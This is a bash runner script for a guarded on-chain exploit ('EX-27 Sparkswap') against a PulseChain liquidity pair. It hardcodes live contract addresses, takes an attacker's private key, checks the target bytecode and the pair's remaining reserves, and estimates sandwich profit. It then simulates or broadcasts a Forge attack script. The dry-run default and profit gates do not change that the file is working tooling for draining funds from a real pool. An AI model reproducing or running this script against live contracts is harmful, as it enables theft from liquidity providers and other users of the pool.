#!/usr/bin/env bash
# EX-27 Sparkswap guarded runner. NO-GO at live state (see ../REPORT.md).
# Safety: default is PREFLIGHT + DRY-RUN (forge script simulation, no broadcast).
# Broadcast only if CONFIRM_BROADCAST=YES and all gates pass.
set -euo pipefail

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$DIR"

: "${RPC_URL:?set RPC_URL (PulseChain RPC endpoint; no key-bearing URLs in files)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY (funded attacker EOA key; never commit)}"
: "${EXPLOIT_AMOUNT_SPARK:?set EXPLOIT_AMOUNT_SPARK in wei (dossier size = 2020758848898013800000000)}"

CHAIN_ID_EXPECTED=369
UNSAFE=0x99Af6805aE3facA9aEc1987b4ba75868291D0Dcf
PAIR=0x9095D464A29Abd1B840C1C5205FB602ae5b011FF
SPARK=0x6386704cD6f7A584EA9D23cccA66aF7EBA5a727e
SDAI=0x30FCB23A906493371b1721C8feb8815804808D74
WPLS=0xA1077a294dDE1B09bB078844df40758a5D0f9a27
ROUTER=0x76C08825b4A675FD6a17A244660BabeB4ADA79d5
EXPECTED_SHA256=52366ab65d5290e8344de992929b2d19dfc00bf986a75d8de6adac4f9ed97950
MIN_PROFIT_USD="${MIN_PROFIT_USD:-5}"

echo "[1/7] chain-id check"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "$CHAIN_ID_EXPECTED" ]; then echo "ABORT: chain-id $CHAIN_ID != $CHAIN_ID_EXPECTED"; exit 1; fi

echo "[2/7] trigger bytecode check (sha256 of 0x-prefixed runtime hex)"
CODE="$(cast code "$UNSAFE" --rpc-url "$RPC_URL")"
HASH="$(printf '%s' "$CODE" | sha256sum | awk '{print $1}')"
if [ "$HASH" != "$EXPECTED_SHA256" ]; then echo "ABORT: 0x99af code hash changed: $HASH"; exit 1; fi

echo "[3/7] live state / not already consumed"
R0="$(cast call "$PAIR" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | head -1 | awk '{print $1}')"
R1="$(cast call "$PAIR" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL" | sed -n '2p' | awk '{print $1}')"
SDaiBal="$(cast call "$SDAI" 'balanceOf(address)(uint256)' "$PAIR" --rpc-url "$RPC_URL" | awk '{print $1}')"
if [ "$SDaiBal" = "0" ] || [ "$R1" = "0" ]; then echo "ABORT: pair 0x9095 already drained/empty (sDAI=$SDaiBal SPARK=$R1)"; exit 1; fi
echo "pair 0x9095 reserves: sDAI=$R0 SPARK=$R1 (pair sDAI bal=$SDaiBal)"

echo "[4/7] derive sender and check SPARK inventory"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
BAL="$(cast call "$SPARK" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "sender=$SENDER SPARK=$BAL required=$EXPLOIT_AMOUNT_SPARK"
if python3 - "$BAL" "$EXPLOIT_AMOUNT_SPARK" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) < int(sys.argv[2]) else 1)
PY
then
  echo "ABORT: sender SPARK balance < EXPLOIT_AMOUNT_SPARK (acquire SPARK first; current route is uneconomic, see REPORT)"; exit 1
fi

echo "[5/7] expected-profit preflight (simple constant-product model, live reserves)"
PROFIT_USD="$(python3 - "$R0" "$R1" "$EXPLOIT_AMOUNT_SPARK" <<'PY'
import sys
from decimal import Decimal, getcontext
getcontext().prec = 50
r0, r1, A = Decimal(sys.argv[1]), Decimal(sys.argv[2]), Decimal(sys.argv[3])
X = Decimal('44322655.445592306579002479')
Y = Decimal('365029453.095159824212528836')
V = Decimal('404151.769779602760178365')
f = Decimal('0.995')
# use live reserves for X/Y if sane, else pinned
try:
    if r0 > 0 and r1 > 0 and r1 > r0 * 2:
        X, Y = r0, r1
except Exception:
    pass
def out(i, rin, rout): return f * i * rout / (rin + f * i)
w = out(A, X, Y); xa, ya = X + A, Y - w; vo = out(V, xa, ya); xv, yv = xa + V, ya - vo
s = out(w, yv, xv); profit = s - A
print(float(max(profit, Decimal(0)) * Decimal('0.00004028')))
PY
)"
echo "estimated gross profit USD (SPARK @ $0.00004028, before exit/bridge): $PROFIT_USD"
if python3 - "$PROFIT_USD" "$MIN_PROFIT_USD" <<'PY'
import sys
sys.exit(0 if float(sys.argv[1]) < float(sys.argv[2]) else 1)
PY
then
  echo "ABORT: expected gross profit \$$PROFIT_USD < MIN_PROFIT_USD \$$MIN_PROFIT_USD (live NO-GO; override MIN_PROFIT_USD only for inspection)"
  exit 1
fi

echo "[6/7] broadcast confirmation gate"
if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then
  echo "DRY-RUN (default): forge script simulation only, no transactions broadcast."
  echo "Set CONFIRM_BROADCAST=YES and nonzero MIN_OUT_FRONT_WPLS / MIN_OUT_BACK_SPARK to broadcast."
  forge script Ex27Sandwich.s.sol:Ex27Sandwich -vvvv --rpc-url "$RPC_URL"
  exit 0
fi
: "${MIN_OUT_FRONT_WPLS:?set nonzero MIN_OUT_FRONT_WPLS before broadcast}"
: "${MIN_OUT_BACK_SPARK:?set nonzero MIN_OUT_BACK_SPARK before broadcast}"
if [ "$MIN_OUT_FRONT_WPLS" = "0" ] || [ "$MIN_OUT_BACK_SPARK" = "0" ]; then echo "ABORT: nonzero min-outs required"; exit 1; fi

echo "[7/7] BROADCASTING (3 same-EOA nonce-ordered calls; prefer direct validator/RPC submission)"
forge script Ex27Sandwich.s.sol:Ex27Sandwich -vvvv --rpc-url "$RPC_URL" --broadcast
